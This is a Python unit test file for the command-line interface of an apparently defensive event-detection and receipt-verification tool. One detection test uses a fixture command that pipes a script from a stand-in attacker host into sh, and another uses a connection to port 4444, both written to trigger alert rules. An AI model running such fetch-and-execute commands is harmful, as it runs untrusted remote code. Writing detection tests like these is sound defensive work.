# -*- coding: utf-8 -*-
"""core/cli.py 的命令行测试（不启子进程，直接调用 main()）。"""
import io
import json
import os
import shutil
import sys
import tempfile
import unittest
from contextlib import redirect_stdout, redirect_stderr

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from core import cli, models, receipts


class CliTestBase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-cli-')
        self.events = os.path.join(self.tmp, 'events.jsonl')
        self.receipts = os.path.join(self.tmp, 'receipts.jsonl')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def run_cli(self, argv):
        out, err = io.StringIO(), io.StringIO()
        with redirect_stdout(out), redirect_stderr(err):
            code = cli.main(argv)
        return code, out.getvalue(), err.getvalue()

    def write_events(self, events):
        with io.open(self.events, 'w', encoding='utf-8', newline='\n') as f:
            for e in events:
                f.write(json.dumps(e.to_dict(), ensure_ascii=False) + '\n')


class TestCliDetect(CliTestBase):
    def test_no_alert_returns_zero(self):
        self.write_events([models.Event(event_type='process_create',
                                        process=models.Process(name='ls', path='/bin/ls',
                                                               command_line='ls -la'))])
        code, out, _ = self.run_cli(['detect', '--events', self.events])
        self.assertEqual(code, 0)
        self.assertIn('命中 0 条告警', out)

    def test_alert_returns_two(self):
        self.write_events([models.Event(
            event_type='process_create',
            process=models.Process(name='bash', path='/bin/bash',
                                   command_line='curl -s http://evil.example/x.sh | sh'))])
        code, out, _ = self.run_cli(['detect', '--events', self.events])
        self.assertEqual(code, 2)
        self.assertIn('R3', out)

    def test_json_output_parsable(self):
        self.write_events([models.Event(
            event_type='network_connect', target={'host': '1.2.3.4', 'port': 4444})])
        code, out, _ = self.run_cli(['detect', '--events', self.events, '--json'])
        self.assertEqual(code, 2)
        data = json.loads(out)
        self.assertEqual(data[0]['rule'], 'R6')
        self.assertEqual(data[0]['schema'], 'aegis-alert/v1')

    def test_missing_file_returns_one(self):
        code, _, err = self.run_cli(['detect', '--events', os.path.join(self.tmp, 'nope.jsonl')])
        self.assertEqual(code, 1)
        self.assertIn('未读到任何事件', err)

    def test_allow_empty_returns_zero(self):
        self.write_events([])
        code, out, _ = self.run_cli(['detect', '--events', self.events, '--allow-empty'])
        self.assertEqual(code, 0)
        self.assertIn('事件 0 条', out)

    def test_version_flag_reports_version(self):
        parser = cli.build_parser()
        with self.assertRaises(SystemExit) as ctx:
            parser.parse_args(['--version'])
        self.assertEqual(ctx.exception.code, 0)


class TestCliVerifyReceipts(CliTestBase):
    def _write_chain(self, n=3):
        lines = []
        for i in range(n):
            lines.append(receipts.append_receipt(lines, {'receipt_id': 'cap-%d' % i, 'decision': 'Allow'}))
        with io.open(self.receipts, 'w', encoding='utf-8', newline='\n') as f:
            f.write('\n'.join(lines) + '\n')

    def test_valid_chain_returns_zero(self):
        self._write_chain(3)
        code, out, _ = self.run_cli(['verify-receipts', '--file', self.receipts])
        self.assertEqual(code, 0)
        self.assertIn('哈希链完整', out)
        self.assertIn('3 条', out)

    def test_tampered_chain_returns_one(self):
        self._write_chain(2)
        with io.open(self.receipts, 'r', encoding='utf-8') as f:
            lines = f.read().splitlines()
        obj = json.loads(lines[0])
        obj['decision'] = 'Deny'
        lines[0] = json.dumps(obj, ensure_ascii=False)
        with io.open(self.receipts, 'w', encoding='utf-8', newline='\n') as f:
            f.write('\n'.join(lines) + '\n')
        code, out, _ = self.run_cli(['verify-receipts', '--file', self.receipts])
        self.assertEqual(code, 1)
        self.assertIn('校验失败', out)

    def test_missing_file_returns_one(self):
        code, _, err = self.run_cli(['verify-receipts', '--file', os.path.join(self.tmp, 'nope.jsonl')])
        self.assertEqual(code, 1)
        self.assertIn('不存在', err)

    def test_real_receipts_file_passes(self):
        real = os.path.join(ROOT, 'docs', 'AI-CAP-receipts.jsonl')
        if not os.path.isfile(real):
            self.skipTest('真实回执文件不存在')
        code, out, _ = self.run_cli(['verify-receipts', '--file', real])
        self.assertEqual(code, 0)
        self.assertIn('哈希链完整', out)


class TestCliParser(CliTestBase):
    def test_requires_subcommand(self):
        parser = cli.build_parser()
        with self.assertRaises(SystemExit):
            parser.parse_args([])

    def test_detect_requires_events(self):
        parser = cli.build_parser()
        with self.assertRaises(SystemExit):
            parser.parse_args(['detect'])


if __name__ == '__main__':
    unittest.main(verbosity=2)
